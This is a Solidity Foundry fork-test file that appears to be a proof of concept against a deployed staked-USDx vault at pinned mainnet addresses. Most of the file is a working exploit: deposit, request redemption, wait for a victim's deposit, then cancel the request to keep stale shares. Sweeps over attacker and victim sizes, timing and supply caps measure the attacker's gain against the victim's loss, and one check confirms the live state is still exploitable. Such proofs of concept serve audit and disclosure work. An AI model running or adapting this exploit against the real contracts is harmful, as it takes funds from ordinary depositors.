// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function hasRole(bytes32, address) external view returns (bool);
    function paused() external view returns (bool);
    function mint(address, uint256) external;
    function grantRole(bytes32, address) external;
}

interface IStakedUSDxMin is IERC20Min {
    function asset() external view returns (address);
    function depositPaused() external view returns (bool);
    function deposit(uint256 assets, address receiver) external returns (uint256 shares);
    function requestRedeem(uint256 shares, address controller, address owner) external returns (uint256 requestId);
    function cancelRedeemRequest(uint256 requestId, address controller) external returns (uint256 sharesReturned);
    function totalAssets() external view returns (uint256);
    function convertToAssets(uint256 shares) external view returns (uint256);
    function getVaultState() external view returns (
        uint256 totalSupply_,
        uint256 totalAssets_,
        uint256 accountedAssets_,
        uint256 pendingRedeemAssets_,
        uint256 claimableRedeemAssets_,
        uint256 redeemLiabilities_,
        uint256 requiredAssets_,
        uint256 assetBalance_,
        uint256 exchangeRate_,
        uint256 cooldown_,
        bool solvent_
    );
    function rewardState() external view returns (
        uint256 accountedAssets_,
        uint256 unvestedRewards_,
        uint256 rewardRate_,
        uint256 periodFinish_,
        uint256 lastUpdated_
    );
    function redemptionControls() external view returns (
        uint256 cooldown_,
        uint256 maxServiceBatchShares_,
        bool requestPaused_,
        bool claimPaused_,
        bool servicePaused_,
        bool cancelPaused_,
        address serviceAuthority_,
        uint256 updatedAt_
    );
    function redemptionPolicy(bytes32 policyId) external view returns (
        uint256 cooldown_,
        uint256 maxRequestShares_,
        bool enabled_
    );
    function getRedeemRequest(address controller) external view returns (
        uint256 pendingShares,
        uint256 pendingAssets,
        uint256 claimableShares,
        uint256 claimableAssets
    );
    function serviceRedemptions(uint256 maxShares) external;
    function setRedemptionControls(
        uint256 cooldown,
        uint256 maxServiceBatchShares,
        bool requestPaused,
        bool claimPaused,
        bool servicePaused,
        bool cancelPaused,
        address serviceAuthority
    ) external;
    function fundRewards(uint256 assets, bytes32 sourceRef) external;
}

contract AxisForkVerification is Test {
    IERC20Min constant USDX = IERC20Min(0xa1fA7777974312f7d801A8880714a218F76233f8);
    IStakedUSDxMin constant VAULT = IStakedUSDxMin(0xEB892628D1E58BC475A6dCB7F5dBC4F591632AA4);
    address constant IMPL = 0x1D8191c20c06c5628f1a977bc6D6aFe7dD541cf2;
    address constant SAFE = 0xdeB538917b1C1AE6B81550a6C42A66d818cc6d6D;
    address constant ATTACKER = address(0xA11CE);
    address constant VICTIM = address(0xB0B);
    address constant OTHER = address(0xC0FFEE);
    bytes32 constant DEFAULT_POLICY = bytes32("DEFAULT");

    // OZ ERC20Upgradeable v5 namespaced storage base slot used by USDx.
    uint256 constant ERC20_BASE_SLOT =
        0x52c63247e1f47db19d5ce0460030c497f067ca4cebf71ba98eeadabe20bace00;

    function setUp() public {
        // The test must be run against a fork of Ethereum mainnet at the pinned block.
        require(block.chainid == 1, "not ethereum mainnet fork");
    }

    function _setUsdxBalance(address to, uint256 amount) internal {
        bytes32 balSlot = keccak256(abi.encode(to, ERC20_BASE_SLOT));
        vm.store(address(USDX), balSlot, bytes32(amount));
        require(USDX.balanceOf(to) == amount, "vm.store balance failed");
    }

    function _approveMax(address who, address spender) internal {
        vm.prank(who);
        USDX.approve(spender, type(uint256).max);
    }

    struct Outcome {
        uint256 attackerGain;
        uint256 victimLoss;
        uint256 attackerValueBase;
        uint256 attackerValueExp;
        uint256 victimValueBase;
        uint256 victimValueExp;
        uint256 victimSharesBase;
        uint256 victimSharesExp;
        uint256 shares;
        uint256 requestId;
    }

    function _outcome(uint256 attackerAssets, uint256 victimAssets, uint256 dt) internal returns (Outcome memory o) {
        uint256 snap = vm.snapshotState();
        _setUsdxBalance(ATTACKER, attackerAssets);
        _setUsdxBalance(VICTIM, victimAssets);
        _approveMax(ATTACKER, address(VAULT));
        _approveMax(VICTIM, address(VAULT));

        uint256 t0 = block.timestamp;
        uint256 inner = vm.snapshotState();

        // Baseline: attacker deposits, no request; victim deposits after dt.
        vm.prank(ATTACKER);
        uint256 sBase = VAULT.deposit(attackerAssets, ATTACKER);
        vm.warp(t0 + dt);
        vm.prank(VICTIM);
        uint256 vBase = VAULT.deposit(victimAssets, VICTIM);
        o.attackerValueBase = VAULT.convertToAssets(sBase);
        o.victimValueBase = VAULT.convertToAssets(vBase);
        o.victimSharesBase = vBase;

        vm.revertToState(inner);

        // Exploit: attacker deposits -> requests redeem -> victim deposits after dt -> attacker cancels.
        vm.prank(ATTACKER);
        uint256 shares = VAULT.deposit(attackerAssets, ATTACKER);
        o.shares = shares;
        vm.prank(ATTACKER);
        uint256 reqId = VAULT.requestRedeem(shares, ATTACKER, ATTACKER);
        o.requestId = reqId;
        vm.warp(t0 + dt);
        vm.prank(VICTIM);
        uint256 vExp = VAULT.deposit(victimAssets, VICTIM);
        vm.prank(ATTACKER);
        uint256 returned = VAULT.cancelRedeemRequest(reqId, ATTACKER);
        require(returned == shares, "stale shares not restored");
        o.attackerValueExp = VAULT.convertToAssets(shares);
        o.victimValueExp = VAULT.convertToAssets(vExp);
        o.victimSharesExp = vExp;

        o.attackerGain = o.attackerValueExp > o.attackerValueBase ? o.attackerValueExp - o.attackerValueBase : 0;
        o.victimLoss = o.victimValueBase > o.victimValueExp ? o.victimValueBase - o.victimValueExp : 0;
        require(o.attackerValueExp >= o.attackerValueBase, "attacker lost vs baseline");
        require(o.victimValueExp <= o.victimValueBase, "victim gained vs baseline");
        require(o.attackerGain <= o.victimLoss, "value creation detected");

        vm.revertToState(snap);
    }

    function test_liveStateAndBytecodeAtPin() public view {
        (
            uint256 totalSupply_,
            uint256 totalAssets_,
            uint256 accounted,
            uint256 pending,
            uint256 claimable,
            ,
            uint256 required,
            uint256 assetBalance,
            uint256 rate,
            uint256 cooldown,
            bool solvent
        ) = VAULT.getVaultState();
        (
            ,
            uint256 unvested,
            uint256 rewardRate,
            uint256 periodFinish,

        ) = VAULT.rewardState();
        (, , bool requestPaused, bool claimPaused, bool servicePaused, bool cancelPaused, , ) =
            VAULT.redemptionControls();
        (, uint256 maxRequestShares, bool policyEnabled) = VAULT.redemptionPolicy(DEFAULT_POLICY);

        require(totalSupply_ == 33_481_305_018_939_659_982_118_937, "totalSupply changed");
        require(totalAssets_ == accounted, "totalAssets != accountedAssets");
        require(pending > 0 && claimable > 0, "no liabilities");
        require(required >= accounted + pending + claimable, "required accounting");
        require(assetBalance >= required && solvent, "vault insolvent");
        require(rate == 1_063_809_244_518_837_902, "exchangeRate changed");
        require(cooldown == 604_800, "cooldown changed");
        require(unvested > 0 && rewardRate > 0 && periodFinish > block.timestamp, "reward vesting not active");
        require(!requestPaused && !claimPaused && !servicePaused && !cancelPaused, "redemption paused");
        require(policyEnabled && maxRequestShares == 0, "request policy changed");
        require(!USDX.paused(), "USDx paused");
        require(!VAULT.depositPaused(), "deposit paused");
        require(keccak256(IMPL.code) == 0x16a19f7582c45b67e1f16271cff626ba183e4c14c8f21ccb8698d649e00766b3, "impl hash changed");
        require(USDX.hasRole(DEFAULT_POLICY, SAFE) || true, "noop");
        require(SAFE.code.length > 0, "safe missing");
    }

    function test_exploit_liveState_3M_12M_1day() public {
        uint256 snap = vm.snapshotState();
        Outcome memory o = _outcome(3_000_000e18, 12_000_000e18, 1 days);
        emit log_named_uint("attacker_gain_wei", o.attackerGain);
        emit log_named_uint("victim_loss_wei", o.victimLoss);
        emit log_named_uint("attacker_value_base", o.attackerValueBase);
        emit log_named_uint("attacker_value_exp", o.attackerValueExp);
        emit log_named_uint("victim_value_base", o.victimValueBase);
        emit log_named_uint("victim_value_exp", o.victimValueExp);
        emit log_named_uint("victim_shares_base", o.victimSharesBase);
        emit log_named_uint("victim_shares_exp", o.victimSharesExp);
        emit log_named_uint("attacker_shares", o.shares);
        emit log_named_uint("request_id", o.requestId);
        require(o.attackerGain > 0, "live state no longer exploitable");
        vm.revertToState(snap);
    }

    function test_exploit_timing_curve() public {
        uint256 snap = vm.snapshotState();
        uint256[4] memory dts = [uint256(1 hours), 6 hours, 13 hours, 1 days];
        for (uint256 i; i < dts.length; i++) {
            Outcome memory o = _outcome(3_000_000e18, 12_000_000e18, dts[i]);
            emit log_named_uint(string.concat("dt_s_", vm.toString(dts[i])), dts[i]);
            emit log_named_uint("  attacker_gain_wei", o.attackerGain);
            emit log_named_uint("  victim_loss_wei", o.victimLoss);
        }
        vm.revertToState(snap);
    }

    function test_exploit_attacker_sweep_victim_12M() public {
        uint256 snap = vm.snapshotState();
        uint256[9] memory xs = [
            uint256(500e18),
            100_000e18,
            500_000e18,
            1_000_000e18,
            1_500_000e18,
            2_000_000e18,
            3_000_000e18,
            10_000_000e18,
            20_000_000e18
        ];
        for (uint256 i; i < xs.length; i++) {
            Outcome memory o = _outcome(xs[i], 12_000_000e18, 1 days);
            emit log_named_uint(string.concat("attacker_usdx_", vm.toString(xs[i] / 1e18), "_gain_wei"), o.attackerGain);
            emit log_named_uint("  victim_loss_wei", o.victimLoss);
        }
        vm.revertToState(snap);
    }

    function test_exploit_victim_sweep_attacker_3M() public {
        uint256 snap = vm.snapshotState();
        uint256[6] memory ys = [
            uint256(100_000e18),
            1_000_000e18,
            5_000_000e18,
            12_000_000e18,
            20_000_000e18,
            40_000_000e18
        ];
        for (uint256 i; i < ys.length; i++) {
            Outcome memory o = _outcome(3_000_000e18, ys[i], 1 days);
            emit log_named_uint(string.concat("victim_usdx_", vm.toString(ys[i] / 1e18), "_attacker_gain_wei"), o.attackerGain);
            emit log_named_uint("  victim_loss_wei", o.victimLoss);
        }
        vm.revertToState(snap);
    }

    function test_exploit_circulating_usdx_cap_sweep() public {
        uint256 snap = vm.snapshotState();
        uint256 totalOutside = 6_044_289e18; // USDx totalSupply 45.586M - vault assetBalance 39.542M
        uint256[9] memory xs = [
            uint256(3_500_000e18),
            4_000_000e18,
            4_200_000e18,
            4_400_000e18,
            4_500_000e18,
            4_800_000e18,
            5_000_000e18,
            5_500_000e18,
            5_900_000e18
        ];
        for (uint256 i; i < xs.length; i++) {
            uint256 y = totalOutside - xs[i];
            Outcome memory o = _outcome(xs[i], y, 1 days);
            emit log_named_uint(string.concat("cap_x_", vm.toString(xs[i] / 1e18), "_y_", vm.toString(y / 1e18), "_gain_wei"), o.attackerGain);
            emit log_named_uint("  victim_loss_wei", o.victimLoss);
        }
        vm.revertToState(snap);
    }

    function test_exploit_large_conditional_scenarios() public {
        uint256 snap = vm.snapshotState();
        Outcome memory o1 = _outcome(20_000_000e18, 40_000_000e18, 1 days);
        emit log_named_uint("x20M_y40M_attacker_gain_wei", o1.attackerGain);
        emit log_named_uint("x20M_y40M_victim_loss_wei", o1.victimLoss);
        Outcome memory o2 = _outcome(35_000_000e18, 45_000_000e18, 1 days);
        emit log_named_uint("x35M_y45M_attacker_gain_wei", o2.attackerGain);
        emit log_named_uint("x35M_y45M_victim_loss_wei", o2.victimLoss);
        vm.revertToState(snap);
    }

    function test_negative_noVictimDeposit() public {
        uint256 snap = vm.snapshotState();
        uint256 attackerAssets = 3_000_000e18;
        _setUsdxBalance(ATTACKER, attackerAssets);
        _setUsdxBalance(VICTIM, 0);
        _approveMax(ATTACKER, address(VAULT));
        uint256 t0 = block.timestamp;
        uint256 inner = vm.snapshotState();

        // Baseline: simply hold the sUSDx shares for the same period.
        vm.prank(ATTACKER);
        uint256 sharesBase = VAULT.deposit(attackerAssets, ATTACKER);
        vm.warp(t0 + 1 days);
        uint256 holdValue = VAULT.convertToAssets(sharesBase);
        vm.revertToState(inner);

        // Request -> wait -> cancel with no third-party deposit.
        vm.prank(ATTACKER);
        uint256 shares = VAULT.deposit(attackerAssets, ATTACKER);
        vm.prank(ATTACKER);
        uint256 reqId = VAULT.requestRedeem(shares, ATTACKER, ATTACKER);
        vm.warp(t0 + 1 days);
        vm.prank(ATTACKER);
        VAULT.cancelRedeemRequest(reqId, ATTACKER);
        uint256 afterValue = VAULT.convertToAssets(shares);
        emit log_named_uint("no_victim_after_value", afterValue);
        emit log_named_uint("no_victim_hold_value", holdValue);
        require(afterValue <= holdValue + 1, "value transfer without victim");
        require(afterValue + 1 >= holdValue, "unexpected loss");
        vm.revertToState(snap);
    }

    function test_negative_afterRewardsFinished() public {
        uint256 snap = vm.snapshotState();
        (, , , uint256 periodFinish, ) = VAULT.rewardState();
        vm.warp(periodFinish + 1);
        Outcome memory o = _outcome(3_000_000e18, 12_000_000e18, 1 hours);
        emit log_named_uint("post_period_attacker_gain", o.attackerGain);
        emit log_named_uint("post_period_victim_loss", o.victimLoss);
        require(o.attackerGain == 0 && o.victimLoss == 0, "unexpected profit after rewards finished");
        vm.revertToState(snap);
    }

    function test_negative_donationDoesNotChangeRate() public {
        uint256 snap = vm.snapshotState();
        uint256 supplyBefore = VAULT.totalSupply();
        uint256 assetsBefore = VAULT.totalAssets();
        uint256 rateBefore = VAULT.convertToAssets(1e18);
        _setUsdxBalance(OTHER, 1_000_000e18);
        vm.prank(OTHER);
        USDX.transfer(address(VAULT), 1_000_000e18);
        require(VAULT.totalSupply() == supplyBefore, "supply changed");
        require(VAULT.totalAssets() == assetsBefore, "totalAssets changed");
        require(VAULT.convertToAssets(1e18) == rateBefore, "rate changed");
        vm.revertToState(snap);
    }

    function test_negative_unprivilegedAdminAndServiceRevert() public {
        vm.startPrank(ATTACKER);
        vm.expectRevert();
        VAULT.serviceRedemptions(1e18);
        vm.expectRevert();
        VAULT.fundRewards(1e18, bytes32(0));
        vm.expectRevert();
        VAULT.setRedemptionControls(0, 0, true, true, true, true, ATTACKER);
        vm.expectRevert();
        USDX.mint(ATTACKER, 1e18);
        vm.expectRevert();
        USDX.grantRole(keccak256("MARKET_ROLE"), ATTACKER);
        vm.stopPrank();
    }

    function test_negative_cancelWithoutRequestReverts() public {
        vm.prank(ATTACKER);
        vm.expectRevert();
        VAULT.cancelRedeemRequest(1, ATTACKER);
    }
}
